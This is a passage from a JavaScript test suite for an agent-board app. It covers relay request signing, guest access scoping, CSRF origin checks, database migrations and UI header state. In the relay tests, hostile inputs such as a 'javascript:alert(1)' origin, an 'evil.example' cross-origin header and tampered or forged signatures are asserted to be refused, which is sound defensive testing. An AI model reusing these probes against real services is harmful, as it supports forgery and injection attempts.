      eq(m.PHONE_ACTIVE_MS, 90_000, 'a phone is active for three of the app\'s 30 s reads');
      eq([aged(34_000).tone, aged(61_000).tone, aged(89_000).tone], ['green', 'green', 'green'], 'a phone 34 s old (just before a read) or one or two reads missed stays green: no grey blink');
      eq(aged(95_000).tone, '', 'three reads missed: grey');
    }
    {
      // Walk away (0.17.12): the mark on the icon, and the switch in the popout.
      const off = m.headerPhones(sh, Date.now(), false);
      const on = m.headerPhones(sh, Date.now(), true);
      const cutOn = m.headerPhones({ ...sh, tunnel: 'retrying' }, Date.now(), true);
      const icon = (p) => m.headerIconHtml(m.headerIcons({ phones: p })[0], false);
      assert(!icon(off).includes('ib-walk') && !off.title.includes('Walk away'), 'Walk away off: no mark, and the title says nothing of it');
      assert(icon(on).includes('class="ib-walk"') && / walk"/.test(icon(on).match(/class="[^"]*"/)[0] + '"') && on.title.endsWith(' · Walk away on') && icon(on).includes('aria-label="Phones and tablets: 1 active · Walk away on"'), 'Walk away on: the mark on the phone icon, and its words in the title and label', icon(on));
      assert(icon(cutOn).includes('ib-walk') && icon(cutOn).includes('class="ib-badge"') && cutOn.tone === 'amber', 'cut off from the service with Walk away on: the amber "!" and the mark both stand');
      const sw = (p) => m.phonesPopHtml(p).match(/<button[^>]*data-hp="walkaway"[^>]*>/)?.[0] ?? '';
      assert(sw(off).includes('aria-checked="false"') && !sw(off).includes('disabled'), 'the switch: off by default, and usable with a phone paired, green or grey');
      assert(sw(m.headerPhones({ ...sh, phones: [sh.phones[1]] }, Date.now(), false)) && !sw(m.headerPhones({ ...sh, phones: [sh.phones[1]] }, Date.now(), false)).includes('disabled'), 'only a grey phone paired: the switch is still usable (costmo: disabled only when none paired)');
      assert(sw(on).includes('aria-checked="true"') && sw(on).includes('role="switch"'), 'on: a switch that says it is on');
      assert(sw(cutOn).includes('disabled') && sw(cutOn).includes('aria-checked="true"') && m.phonesPopHtml(cutOn).includes('Locked until the service is back.'), 'cut off from the service: disabled, its value kept, and why');
      assert(m.phonesPopHtml(on).includes('Phone alerts, even at your desk.'), 'the line under it says what changes');
      // QA 0.17.12 F1: keyed by an id, so patchBody patches it in place and focus stays on it.
      assert(sw(off).includes('id="hp-walkaway"') && sw(on).includes('id="hp-walkaway"'), 'the switch carries the same id on and off, so a press keeps its focus');
      // QA 0.17.12 F2: a poll asked before the switch's answer carries the answer.
      const pin = { value: true, upTo: 4 };
      eq(m.keepWalk({ push: { walk_away: false }, x: 1 }, 3, pin), { push: { walk_away: true }, x: 1 }, 'a state asked before the answer: the answered value');
      eq(m.keepWalk({ push: { walk_away: false } }, 4, pin).push.walk_away, true, 'the last state asked before the answer: still the answered value');
      eq(m.keepWalk({ push: { walk_away: false } }, 5, pin).push.walk_away, false, 'a state asked after the answer: the board\'s word, whatever it is');
      eq(m.keepWalk({ push: { walk_away: false } }, 1, null).push.walk_away, false, 'no answer yet: the board\'s word');
      // QA 0.17.12 I1 (0.17.15): a poll asked before the answer but answered
      // after ANOTHER client's change carries a later write count, and is the board's word.
      const rpin = { value: true, upTo: 4, rev: 7 };
      eq(m.keepWalk({ push: { walk_away: false, walk_away_rev: 8 } }, 3, rpin).push, { walk_away: false, walk_away_rev: 8 }, 'a state asked before the answer that carries a later change: the board\'s word, not the pin');
      eq(m.keepWalk({ push: { walk_away: false, walk_away_rev: 6 } }, 3, rpin).push, { walk_away: true, walk_away_rev: 7 }, 'a state asked before the answer and older than it: the answered value');
      eq(m.keepWalk({ push: { walk_away: false, walk_away_rev: 7 } }, 4, rpin).push.walk_away, true, 'the same write as the answer: the answered value');
      eq(m.keepWalk({ push: { walk_away: false } }, 3, rpin).push.walk_away, true, 'a board that says no count: the pin stands, as before');
    }

    eq(m.headerIcons({ phones: pp, boards: [{ id: 'b' }], people: pe, building: { label: 'Main', title: 't' } }).map((i) => i.kind), ['phones', 'boards', 'people', 'buildings'],
      'left to right: phones, boards shared with you, people, then the building rightmost');
    eq(m.headerIcons({}), [], 'nothing that applies: no icons (and no divider)');
    const bi = m.headerIconHtml({ kind: 'buildings', glyph: 'buildings', tone: '', title: 'Building: <Main>', label: '<Main>' }, true);
    assert(bi.includes('class="ib wide open"') && bi.includes('&lt;Main&gt;') && bi.includes('aria-expanded="true"'), 'the building button carries its name, escaped, and says when its popout is open');

    const server = { version: '0.17.3', commit: '872cdb7daa', port: 6724, db_path: '/x/board.db', claim_ttl_minutes: 15, session_ttl_minutes: 30, now: '2026-12-03T02:01:44.000Z' };
    const ab = m.aboutPopHtml({ server, totals: { live_sessions: 4 }, update: 'You have the latest', uptime: '3h 12m' });
    for (const k of ['0.17.3 (872cdb7)', '6724', '/x/board.db', '3h 12m', '15 min', '4 live · session TTL 30 min', '2026-12-03 02:01:44Z', 'You have the latest', 'data-hp="check"']) assert(ab.includes(k), `ⓘ carries ${k}`);
    const ag = m.aboutPopHtml({ server, viewer: { role: 'guest', remote: true, machine: 'costmo4.local' }, update: 'You have the latest' });
    assert(!ag.includes('6724') && !ag.includes('/x/board.db') && !ag.includes('data-hp="check"') && ag.includes('costmo4.local'), 'a guest sees no port, database or update, and is told which computer the board is on');
    assert(!m.aboutPopHtml({ server, update: null }).includes('data-hp="check"'), 'a browser on a board that takes no updates is offered no check');
    assert(m.aboutPopHtml({ server, update: null, inApp: true, app: '0.17.3' }).includes('data-hp="check"') && m.aboutPopHtml({ server, inApp: true, app: '0.17.3' }).includes('Orchestratinator Desktop 0.17.3'), 'in the app: its version, and Check for updates handed to the app');
  }

  console.log('\nthe board: who is connected from another computer (the header\'s people)');
  {
    const { noteGuestSeen, guestPresence, GUEST_LIVE_MS, GUEST_RECENT_MS } = await import('../src/floor.js');
    const t0 = Date.parse('2026-12-03T02:00:00Z');
    const seen = new Map();
    noteGuestSeen(seen, 'op_a', 'Dana', t0);
    noteGuestSeen(seen, 'op_a', 'Dana', t0 + 10_000);
    eq(seen.get('op_a').since, t0, 'requests close together are one spell');
    noteGuestSeen(seen, 'op_a', 'Dana', t0 + 10_000 + GUEST_LIVE_MS + 1);
    eq(seen.get('op_a').since, t0 + 10_000 + GUEST_LIVE_MS + 1, 'a gap longer than the live window starts a new one');
    const now = t0 + 10_000 + GUEST_LIVE_MS + 1;
    noteGuestSeen(seen, 'op_b', 'Lee', now - GUEST_LIVE_MS - 5_000);
    noteGuestSeen(seen, 'op_c', 'Gone', now - GUEST_RECENT_MS - 1);
    const hosts = [
      { operator: null, last_seen: '2026-12-03 02:00:00' },
      { operator: 'op_h', operator_name: 'Host Only', last_seen: new Date(now - 20_000).toISOString().replace('T', ' ').replace('Z', '') },
    ];
    eq(guestPresence(seen, hosts, now).map((g) => [g.op, g.state]), [['op_a', 'connected'], ['op_h', 'connected'], ['op_b', 'reconnecting']].sort((x, y) => ({ op_a: 'Dana', op_h: 'Host Only', op_b: 'Lee' }[x[0]]).localeCompare({ op_a: 'Dana', op_h: 'Host Only', op_b: 'Lee' }[y[0]])),
      'heard from just now, or a live host: connected; heard from within five minutes: reconnecting; older: left out; the owner\'s own host is nobody');
    eq(guestPresence(seen, hosts, now).find((g) => g.op === 'op_b').since, null, 'a reconnecting guest has no "since"');
    assert(!guestPresence(seen, hosts, now, new Set(['op_h'])).some((g) => g.op === 'op_h'), 'a guest whose access ended is not kept on by its host\'s last heartbeat');
    // QA's C4 (0.17.4): a live host is "connected" past the guest's own 30 s.
    const old = [{ operator: 'op_old', operator_name: 'Old Host', last_seen: new Date(now - 60_000).toISOString().replace('T', ' ').replace('Z', '') }];
    eq(guestPresence(new Map(), old, now).map((g) => [g.op, g.state]), [['op_old', 'connected']], 'a guest heard from only by its host, 60 s ago and still live, reads connected');
  }

  console.log('\nthe page: what it says when its board does not answer');
  {
    const src = source('src/ui/floor.js');
    const fn = src.match(/  function boardDownWords\(status, code\) \{[\s\S]*?\n  \}\n/)?.[0];
    assert(!!fn, 'boardDownWords is in floor.js');
    const words = new Function(`${fn}; return boardDownWords;`)();
    assert(/offline, or its Orchestratinator app was quit/.test(words(503, 'board_offline')), 'the service\'s board_offline: the computer is offline or the app was quit');
    assert(/session for this board has ended/.test(words(401, 'session_required')), 'a session that ended: sign in again');
    assert(/isn.t answering/.test(words(0, null)) && /isn.t answering/.test(words(502, 'board_unreachable')), 'no answer at all, or the tunnel dropped: the board is not answering');
    for (const w of [words(503, 'board_offline'), words(401, null), words(0, null)]) assert(/Nothing can be sent|Sign in again/.test(w), `each says what follows from it: "${w.slice(0, 40)}…"`);
    assert(src.includes('const canChat = !!h?.live && !held && !ui.boardDown;'), 'and the desk\'s box takes nothing while it stands');
  }

  console.log('\nbuildings: the default is Headquarters, and a board from the first day is renamed once');
  {
    const { openDb, makeStore } = await import('../src/db.js');
    const path = `./data/service-mig-${process.pid}.db`;
    for (const ext of ['', '-wal', '-shm']) rmSync(path + ext, { force: true });
    let db = openDb(path);
    eq(makeStore(db).listBuildings().map((b) => b.name), ['Headquarters'], 'a new board\'s default is Headquarters');
    // The board 4bdd410 made: a default called Main, and no migration row.
    db.prepare("UPDATE buildings SET name = 'Main' WHERE is_default = 1").run();
    db.prepare("DELETE FROM settings WHERE key = 'migration.headquarters'").run();
    db.close();
    db = openDb(path);
    eq(makeStore(db).listBuildings().map((b) => b.name), ['Headquarters'], 'a default still called Main takes the new name at the next start');
    db.prepare("UPDATE buildings SET name = 'Main' WHERE is_default = 1").run();
    db.close();
    db = openDb(path);
    eq(makeStore(db).listBuildings().map((b) => b.name), ['Main'], 'once: a building the operator names Main afterwards keeps it');
    db.close();
    for (const ext of ['', '-wal', '-shm']) rmSync(path + ext, { force: true });
  }

  // The start's clean-up of what 0.17.0 filed (src/db.js, beside the
  // awaiting_code column; QA's review of #73: each of its three statements
  // made inert stayed green). A Claude Code that ended by itself stopped
  // being an error on 2026-12-01: a board from before holds the state and
  // the turns that said it was one.
  console.log('\nthe start\'s clean-up of a board 0.17.0 filed: an ended Claude Code is no error');
  {
    const { openDb } = await import('../src/db.js');
    const path = `./data/service-exited-${process.pid}.db`;
    for (const ext of ['', '-wal', '-shm']) rmSync(path + ext, { force: true });
    let db = openDb(path);
    // 0.17.0's shape for these two tables: no turns.code, no awaiting_code.
    db.exec('ALTER TABLE turns DROP COLUMN code');
    db.exec('ALTER TABLE agent_sessions DROP COLUMN awaiting_code');
    const ended = (why) => `the desk's Claude Code ended (${why}). The next message starts it again.`;
    const turn = db.prepare('INSERT INTO turns (channel, agent, session_id, role, text, tool_name) VALUES (?, ?, ?, ?, ?, ?)');
    const T = {
      sigterm: turn.run('f', 'a', 's1', 'error', ended('SIGTERM'), null).lastInsertRowid,
      c143: turn.run('f', 'a', 's1', 'error', ended('code 143'), null).lastInsertRowid,
      c1: turn.run('f', 'a', 's1', 'error', ended('code 1') + '\nboom', null).lastInsertRowid,
      api: turn.run('f', 'a', 's2', 'error', 'overloaded_error: Overloaded', null).lastInsertRowid,
      said: turn.run('f', 'a', 's1', 'assistant', ended('SIGTERM'), null).lastInsertRowid,
      reply: turn.run('f', 'a', 's1', 'assistant', 'done', null).lastInsertRowid,
    };
    const sess = db.prepare("INSERT INTO agent_sessions (session_id, channel, agent, awaiting_kind, awaiting_message, awaiting_since) VALUES (?, 'f', ?, ?, ?, datetime('now'))");
    sess.run('s1', 'a', 'error', ended('code 1'));
    sess.run('s2', 'b', 'error', 'overloaded_error: Overloaded');
    sess.run('s3', 'c', 'permission_prompt', 'Claude needs your permission to use Bash');
    sess.run('s4', 'd', 'error', ended('SIGTERM'));
    db.close();
    const read = () => {
      const d = openDb(path);
      const turns = d.prepare('SELECT id, role, text, tool_name, code FROM turns ORDER BY id').all();
      const sessions = d.prepare('SELECT session_id, awaiting_kind, awaiting_message, awaiting_since IS NOT NULL AS since, awaiting_code FROM agent_sessions ORDER BY session_id').all();
      d.close();
      return { turns, sessions };
    };
    const first = read();
    const byId = (id) => first.turns.find((t) => t.id === Number(id)) ?? null;
    eq([byId(T.sigterm), byId(T.c143)], [null, null], 'an end somebody asked for (SIGTERM, code 143) is taken out of the conversation');
    eq(byId(T.c1) && [byId(T.c1).role, byId(T.c1).tool_name, byId(T.c1).code, byId(T.c1).text], ['context', 'host', 'agent_exited', `${ended('code 1')}\nboom`], 'any other end becomes the quiet host line it is today, with its code, the words kept');
    eq([byId(T.api)?.role, byId(T.api)?.code, byId(T.said)?.role, byId(T.reply)?.text], ['error', null, 'assistant', 'done'], 'an error that is not an end, and an agent\'s own words that quote one, are kept as they were');
    eq(first.sessions.map((r) => [r.session_id, r.awaiting_kind, r.awaiting_message, r.since, r.awaiting_code]), [
      ['s1', null, null, 0, null],
      ['s2', 'error', 'overloaded_error: Overloaded', 1, null],
      ['s3', 'permission_prompt', 'Claude needs your permission to use Bash', 1, null],
      ['s4', null, null, 0, null],
    ], 'a desk standing as an error for an ended Claude Code stands as nothing; one for Claude Code\'s own error, and a prompt, still stand');
    eq(read(), first, 'and a second start changes nothing');
    for (const ext of ['', '-wal', '-shm']) rmSync(path + ext, { force: true });
  }

  console.log('\nrelay: a board with no secret refuses a relayed request, never serves it as local');
  {
    const r = await json(await fetch(`${A}/api/floor`, { headers: sign(owner()) }));
    eq([r.status, r.body.code], [403, 'relay_not_configured'], 'a well-signed request to a Docker board is refused');
    const half = await json(await fetch(`${A}/api/state`, { headers: { 'x-orch-relay-sig': 'ab' } }));
    eq(half.body.code, 'relay_not_configured', 'a signature header alone is refused too');
    assert(plain.out.text.includes('relay     OFF'), 'its start says relay OFF');
    eq((await fetch(`${A}/api/state`)).status, 200, 'and a request with neither header is as it always was');
  }

  console.log('\nrelay: the app\'s board verifies, and refuses each fault in its own words');
  {
    assert(relayed.out.text.includes('relay     ON (secret set, 64 chars)') && !relayed.out.text.includes(SECRET), 'its start says relay ON with the secret\'s length, never the secret');
    eq((await fetch(`${B}/api/state`, { headers: sign(owner()) })).status, 200, 'an owner\'s signed request is served');
    eq((await fetch(`${B}/api/state`)).status, 200, 'a request with no relay header is served as before');
    const code = async (headers, path = '/api/state') => (await json(await fetch(`${B}${path}`, { headers }))).body?.code;
    eq(await code(sign(owner(), 'z'.repeat(64))), 'relay_bad_signature', 'signed with another secret: refused');
    const good = sign(owner());
    eq(await code({ ...good, 'x-orch-relay-sig': good['x-orch-relay-sig'].toUpperCase() }), 'relay_bad_signature', 'an uppercase signature is not the contract\'s: refused');
    eq(await code({ 'x-orch-relay': good['x-orch-relay'] }), 'relay_bad_signature', 'a payload with no signature: refused');
    const tampered = Buffer.from(JSON.stringify({ ...owner(), name: 'Mallory' })).toString('base64url');
    eq(await code({ 'x-orch-relay': tampered, 'x-orch-relay-sig': good['x-orch-relay-sig'] }), 'relay_bad_signature', 'a payload changed after signing: refused');
    // The key is the secret string's bytes, not its decoded value (msg 4397).
    const raw = Buffer.from(JSON.stringify(owner())).toString('base64url');
    const decodedKey = createHmac('sha256', Buffer.from(SECRET, 'hex')).update(raw).digest('hex');
    eq(await code({ 'x-orch-relay': raw, 'x-orch-relay-sig': decodedKey }), 'relay_bad_signature', 'signed with the secret\'s decoded bytes: refused (the key is the string as given)');
    eq(await code(sign({ ...owner(), v: 2 })), 'relay_bad_signature', 'an unknown version: refused');
    for (const f of ['op', 'name', 'origin', 'iat', 'role']) {
      const p = owner(); delete p[f];
      eq(await code(sign(p)), 'relay_bad_signature', `no ${f}: refused`);
    }
    eq(await code(sign(owner({ op: 'x'.repeat(65) }))), 'relay_bad_signature', 'an op over 64 characters: refused');
    eq(await code(sign(owner({ origin: `${ORIGIN}/` }))), 'relay_bad_signature', 'an origin with a trailing slash is not an origin: refused');
    eq(await code(sign(owner({ origin: 'javascript:alert(1)' }))), 'relay_bad_signature', 'an origin that is not http(s): refused');
    eq(await code(sign(owner({ role: 'admin' }))), 'relay_role', 'a role other than owner or guest: refused');
    eq(await code(sign(owner({ role: 'guest' }))), 'relay_bad_signature', 'a guest with no buildings: refused as malformed');
    eq(await code(sign(owner({ role: 'guest', buildings: ['x'.repeat(65)] }))), 'relay_bad_signature', 'a guest building id over 64 characters: refused');
    const viewer = (await (await fetch(`${B}/api/floor`, { headers: sign(owner()) })).json()).viewer;
    eq([viewer.remote, viewer.name, typeof viewer.machine === 'string' && viewer.machine.length > 0, viewer.role], [true, 'Chris', true, 'owner'], 'a remote viewer is told it is remote, its name, its role, and the board\'s computer');
    eq((await (await fetch(`${B}/api/state`)).json()).viewer, { remote: false }, 'at the keyboard, not remote and no machine named');
    eq(await code(sign(owner({ iat: Date.now() - 301_000 }))), 'relay_stale', 'signed more than five minutes ago: refused');
    eq(await code(sign(owner({ iat: Date.now() + 301_000 }))), 'relay_stale', 'signed more than five minutes ahead: refused');
    eq(await code({ ...sign(owner()), origin: 'https://evil.example' }), 'relay_cross_origin', 'a page on another site than the one served: refused');
    eq((await fetch(`${B}/api/state`, { headers: { ...sign(owner()), origin: ORIGIN } })).status, 200, 'from the origin it was served on: served');
    const notJson = Buffer.from('not json').toString('base64url');
    eq(await code({ 'x-orch-relay': notJson, 'x-orch-relay-sig': createHmac('sha256', SECRET).update(notJson).digest('hex') }), 'relay_bad_signature', 'a signed payload that is not JSON: refused');
  }

  console.log('\nrelay: the CSRF lock reads the relayed origin, and the remote owner acts as the keyboard does');
  {
    // Host is the loopback; Origin is the public page. Locally that is a
    // cross-origin write and refused; relayed with that origin it is the page.
    const plainCross = await json(await post(B, '/api/admin/building/create', { name: 'NoSig' }, { origin: ORIGIN }));
    eq(plainCross.status, 403, 'unsigned, a write from the public origin is cross-origin and refused');
    const made = await json(await post(B, '/api/admin/building/create', { name: 'Remote' }, { ...sign(owner()), origin: ORIGIN }));
    eq([made.status, made.body.name], [200, 'Remote'], 'signed, the same write from the page it was served on is the owner\'s, and done');
    const rows = (await (await fetch(`${B}/api/activity?limit=50`)).json()).rows;
    const row = rows.find((r) => r.kind === 'admin.building.create');
    eq(row?.actor, 'Chris (remote)', 'the audit row names the remote operator, not the literal "operator"');
    await post(B, '/api/admin/building/create', { name: 'Local' });
    const local = (await (await fetch(`${B}/api/activity?limit=50`)).json()).rows.find((r) => r.kind === 'admin.building.create' && r.detail?.includes('Local'));
    eq(local?.actor, 'operator', 'a write at the keyboard is still "operator"');
  }

  console.log('\nrelay: what opens on the board machine\'s own screen is refused remotely, in words');
  {
    for (const path of ['/api/floor/attach', '/api/floor/claude', '/api/floor/handback', '/api/floor/pick', '/api/floor/signin']) {
      const r = await json(await post(B, path, { channel: 'x', agent: 'y', host_id: 'h' }, { ...sign(owner()), origin: ORIGIN }));
      eq([r.status, r.body.code], [409, 'relay_local_only'], `${path}: 409 relay_local_only`);
      assert(typeof r.body.error === 'string' && /computer the board runs on/.test(r.body.error), `${path}: says why, and what to do instead`);
    }
    const open = await json(await post(B, '/api/floor/open', { channel: 'x', agent: 'y' }, { ...sign(owner()), origin: ORIGIN }));
    assert(open.body?.code !== 'relay_local_only', 'Open on the floor is not one of them (it opens nothing on that screen)');
    const local = await json(await post(B, '/api/floor/attach', { channel: 'x', agent: 'y' }));
    assert(local.body?.code !== 'relay_local_only', 'at the keyboard, Open in Claude is as it was');
  }

  console.log('\nnothing under /api is kept by a browser, and the page\'s files are as before (0.19.3)');
  {
    // 0.19.2's changes-only answers each had an address of their own and no
    // cache header, so a browser saved every one as a file.
    const cc = (r) => r.headers.get('cache-control');
    const whole = await fetch(`${A}/api/floor`);
    const rev = (await whole.json()).rev;
    eq(cc(whole), 'no-store', '/api/floor whole');
    eq(cc(await fetch(`${A}/api/floor?since=${encodeURIComponent(rev)}`)), 'no-store', '/api/floor?since=<rev>, the answer a browser kept as a file each time');
    for (const p of ['/api/state', '/api/state?since=x', '/api/activity?limit=5', '/api/buildings', '/API//Floor/']) eq(cc(await fetch(`${A}${p}`)), 'no-store', p);
    const posted = await post(A, '/api/floor/chat', {});
    eq([posted.status, cc(posted)], [400, 'no-store'], 'a refusal by a route (a chat with nothing in it)');
    const unknown = await fetch(`${A}/api/no-such-route`);
    eq([unknown.status, cc(unknown)], [404, 'no-store'], 'an address no route answers');
    const refused = await fetch(`${A}/api/floor`, { headers: sign(owner()) });
    eq([refused.status, cc(refused)], [403, 'no-store'], 'a refusal before any route (relay_not_configured)');
    eq(cc(await fetch(`${B}/api/floor`, { headers: sign(owner()) })), 'no-store', 'a relayed owner\'s read');
    const ctl = new AbortController();
    const stream = await fetch(`${A}/api/floor/stream?channel=alpha&agent=dev`, { signal: ctl.signal });
    eq([stream.status, cc(stream)], [200, 'no-cache, no-transform'], 'the live stream keeps its own header');
    ctl.abort();
    await stream.body?.cancel().catch(() => {});
    for (const p of ['/', '/app.js', '/health']) {
      const r = await fetch(`${A}${p}`);
      await r.arrayBuffer();
      assert(r.ok && cc(r) !== 'no-store', `${p} keeps its own (${cc(r)})`);
    }
  }

  console.log('\nM2: a guest sees only its card\'s buildings, and none of the board\'s administration');
  const hdr = (p) => ({ ...sign(p), origin: ORIGIN });
  const shared = (await json(await post(B, '/api/admin/building/create', { name: 'Shared' }))).body.id;
  await floor(B, 'open-floor');
  await floor(B, 'private');
  await post(B, '/api/admin/floor/building', { channel: 'open-floor', building: shared });
  const guest = (over = {}) => owner({ op: 'op_g', name: 'Gail', role: 'guest', buildings: [shared], ...over });
  // The Teams view's layout (0.18.4): each operator's own, per building. A
  // guest stores its own for a building its card opens, and never reads or
  // writes the owner's; the owner relayed (a phone, the app's hop) is the
  // owner at the keyboard. The owner's half and the refusals are test:floor's.
  console.log('\nthe Teams view\'s layout: a guest keeps its own (0.18.4)');
  {
    const tlGet = (b, who) => fetch(`${B}/api/floor/teams-layout?building=${encodeURIComponent(b)}`, { headers: who ? hdr(who) : {} }).then(json);
    const tlSet = async (b, lay, who) => json(await post(B, '/api/floor/teams-layout', { building: b, ...lay }, who ? hdr(who) : {}));
    const mine = { cols: 1, columns: [['open-floor']], folded: ['open-floor'] };
    const theirs = { cols: 2, columns: [['open-floor'], ['private']], folded: [] };
    eq((await tlSet(shared, theirs)).status, 200, 'the fixture: the owner, at the keyboard, keeps a layout for the shared building');
    eq((await tlGet(shared, guest())).body.layout, null, 'a guest does not read the owner\'s: it has none of its own yet');
    eq(await tlSet(shared, mine, guest()).then((r) => [r.status, r.body.ok]), [200, true], 'a guest stores its own for a building its card opens');
    eq([(await tlGet(shared, guest())).body.layout, (await tlGet(shared)).body.layout], [mine, theirs], 'and each reads back its own: the guest\'s, and the owner\'s as it was');
    eq((await tlGet(shared, guest({ op: 'op_other', name: 'Ola' }))).body.layout, null, 'another guest has its own (none)');
    eq((await tlGet(shared, owner())).body.layout, theirs, 'the owner relayed is the owner at the keyboard: one layout, whichever door');
    const other = await tlSet('b_notshared0', mine, guest());
    eq([other.status, other.body.code], [403, 'relay_guest_scope'], 'a guest naming a building its card does not open is refused');
    eq((await tlGet('b_notshared0', guest())).body.code, 'relay_guest_scope', 'reading one too');
  }
  {
    const f = await (await fetch(`${B}/api/floor`, { headers: hdr(guest()) })).json();
    eq(f.channels.map((c) => c.channel), ['open-floor'], 'its floor payload holds the shared building\'s floor alone');
    eq(f.buildings.map((b) => b.id), [shared], 'and that building alone');
    eq([f.viewer.role, f.viewer.op], ['guest', 'op_g'], 'and says it is a guest, by its operator id');
    // Who is connected is the owner's to read (the header's people, 2026-12-02).
    eq(f.guests, undefined, 'a guest is not told who else is connected');
    const seenBy = (await (await fetch(`${B}/api/floor`, { headers: hdr(owner()) })).json()).guests ?? [];
    eq(seenBy.filter((g) => g.op === 'op_g').map((g) => [g.name, g.state, typeof g.since]), [['Gail', 'connected', 'string']], 'the owner reads the guest whose request it just took as connected, by its op and name, since when');
    eq((await (await fetch(`${B}/api/floor`)).json()).guests.some((g) => g.op === 'op_g'), true, 'and so does the owner at the keyboard');
    await fetch(`${B}/api/floor`, { headers: hdr(guest({ op: 'op_refused', buildings: ['b_unknown000'] })) });
    await fetch(`${B}/api/admin/backup`, { headers: hdr(guest({ op: 'op_refused2' })) });
    const after = (await (await fetch(`${B}/api/floor`)).json()).guests.map((g) => g.op);
    assert(after.includes('op_refused') && !after.includes('op_refused2'), 'a request that reached the board counts (an empty card still reads its floor); one the guest scope refused never reaches it');
    // A guest whose access ends is gone at once, not "reconnecting" for five
    // minutes (desktop-dev's header walk, 2026-12-02).
    const guestsNow = async () => ((await (await fetch(`${B}/api/floor`)).json()).guests ?? []).map((g) => g.op);
    await fetch(`${B}/api/floor`, { headers: hdr(guest({ op: 'op_cut', name: 'Cut' })) });
    assert((await guestsNow()).includes('op_cut'), 'the fixture: a guest the board just heard from is listed');
    eq((await json(await fetch(`${B}/api/relay/access`, { method: 'POST', headers: { 'content-type': 'application/json', ...hdr(owner()) }, body: JSON.stringify({ op: 'op_cut', buildings: [] }) }))).status, 200, 'the fixture: the service ends its access');
    assert(!(await guestsNow()).includes('op_cut'), 'a guest whose access ended (revoked, unshared, disconnected, paused) leaves the list at once');
    // A late request, signed before the cut and still in flight, does not bring
    // it back (0.17.4, QA's C2); a grant does.
    await fetch(`${B}/api/floor`, { headers: hdr(guest({ op: 'op_cut', name: 'Cut', iat: Date.now() - 2000 })) });
    eq((await guestsNow()).includes('op_cut'), false, 'a request signed before the cut, arriving after it, does not list it again');
    eq((await json(await fetch(`${B}/api/relay/access`, { method: 'POST', headers: { 'content-type': 'application/json', ...hdr(owner()) }, body: JSON.stringify({ op: 'op_cut', buildings: [shared] }) }))).status, 200, 'the fixture: the service grants its access again (a reconnect)');
    await fetch(`${B}/api/floor`, { headers: hdr(guest({ op: 'op_cut', name: 'Cut' })) });
    assert((await guestsNow()).includes('op_cut'), 'and once its access is granted again, it is listed when it is heard from');
    const st = await (await fetch(`${B}/api/state`, { headers: hdr(guest()) })).json();
    eq(st.channels.map((c) => c.channel), ['open-floor'], 'its board payload holds the same floor');
    eq(Object.keys(st.server).sort(), ['now', 'version'], 'and nothing of the board\'s machine: no db path, port or commit');
    const act = (await (await fetch(`${B}/api/activity?limit=100`, { headers: hdr(guest()) })).json()).rows;
    assert(act.length > 0 && act.every((r) => r.channel === 'open-floor'), 'its activity feed is its floors\' only');
    eq((await (await fetch(`${B}/api/buildings`, { headers: hdr(guest()) })).json()).buildings.map((b) => b.id), [shared], 'GET /api/buildings: its building only');
    {
      // Renames (0.18.4's renamed[]): a guest had every one on the board until
      // 0.19.2, because the list was made before its floors were cut.
      const at = (h) => async (path) => (await fetch(`${B}${path}`, { headers: h })).json();
      const mainB = (await at({})('/api/buildings')).buildings.find((b) => b.default).id;
      const one = at(hdr(guest())); const none = at(hdr(guest({ buildings: [] }))); const main = at(hdr(guest({ buildings: [mainB] }))); const own = at({});
      const says = (b) => (b.renamed ?? b.set?.renamed ?? []).map((x) => `${x.channel ?? ''}:${x.from}>${x.to}`).sort();
      for (const f of ['rn-ours', 'rn-vault']) { await floor(B, f); }
      await post(B, '/api/admin/floor/building', { channel: 'rn-ours', building: shared });
      const start = { one: await one('/api/floor?since='), none: await none('/api/floor?since='), own: await own('/api/floor?since=') };
      eq([says(start.one), says(start.none), says(start.own)], [[], [], []], 'the fixture: nothing is renamed yet');
      const rn = async (path, body) => (await json(await post(B, path, body))).status;
      eq([await rn('/api/admin/rename/agent', { channel: 'rn-ours', agent: 'dev', to: 'dev-ours' }), await rn('/api/admin/rename/agent', { channel: 'rn-vault', agent: 'dev', to: 'dev-vault' }),
        await rn('/api/admin/rename/floor', { channel: 'rn-ours', to: 'rn-ours-now' }), await rn('/api/admin/rename/floor', { channel: 'rn-vault', to: 'rn-vault-now' })], [200, 200, 200, 200], 'the fixture: an agent and a floor renamed in each of two buildings');
      const ours = [':rn-ours>rn-ours-now', 'rn-ours-now:dev>dev-ours']; const vault = [':rn-vault>rn-vault-now', 'rn-vault-now:dev>dev-vault'];
      eq([says(await one('/api/floor')), says(await one(`/api/floor?since=${start.one.rev}`))], [ours, ours], 'a guest of one building is told of its own floors\' renames, whole and as changes');
      const nothing = [await none('/api/floor'), await none(`/api/floor?since=${start.none.rev}`)];
      eq([says(nothing[0]), /rn-/.test(JSON.stringify(nothing))], [[], false], 'a guest whose card opens nothing is told of none, and no renamed floor is named anywhere in its answer');
      eq([says(await main('/api/floor')), says(await own('/api/floor')), says(await own(`/api/floor?since=${start.own.rev}`))], [vault, [...ours, ...vault].sort(), [...ours, ...vault].sort()], 'a guest of the other building has the other two, and the owner all four, both ways');
      // The same names by the other doors a guest has.
      const mine = JSON.stringify([await one('/api/floor'), await one('/api/state'), await one('/api/activity?limit=1000'), await one('/api/buildings')]);
      eq([/vault/.test(mine), /renamed from rn-ours to rn-ours-now/.test(mine)], [false, true], 'nothing of the other building\'s renames on its floor, its state or its activity, and its own are in its activity');
      const old = await json(await fetch(`${B}/api/floor/turns?channel=rn-vault&agent=dev-vault`, { headers: hdr(guest()) }));
      eq([old.status, old.body?.code, /rn-vault/.test(JSON.stringify(old.body))], [403, 'relay_guest_scope', false], 'asked for by its old id, a floor outside its card is refused without being told what it is called now');
      // The board's own rows are no floor's: they read as the default building's.
      await post(B, '/api/admin/building/rename', { id: shared, name: 'Shared once' });
      await post(B, '/api/admin/building/rename', { id: shared, name: 'Shared' });
      const told = (rows) => rows.filter((r) => r.channel === '(server)').map((r) => r.kind);
      const feed = (await main('/api/activity?limit=1000')).rows;
      eq([told(feed), feed.length > 0, told((await own('/api/activity?limit=1000')).rows).includes('admin.building.rename')], [[], true, true], 'a guest of the default building has its floors\' activity and none of the board\'s own (another building\'s rename); the owner has them');
      for (const c of ['rn-ours-now', 'rn-vault-now']) await post(B, '/api/admin/channel/delete', { channel: c, confirm: c });
      // A floor deleted is in no building any more, so its rows read as the default one's.
      const gone = (b, c) => b.rows.filter((x) => x.channel === c).map((x) => x.kind);
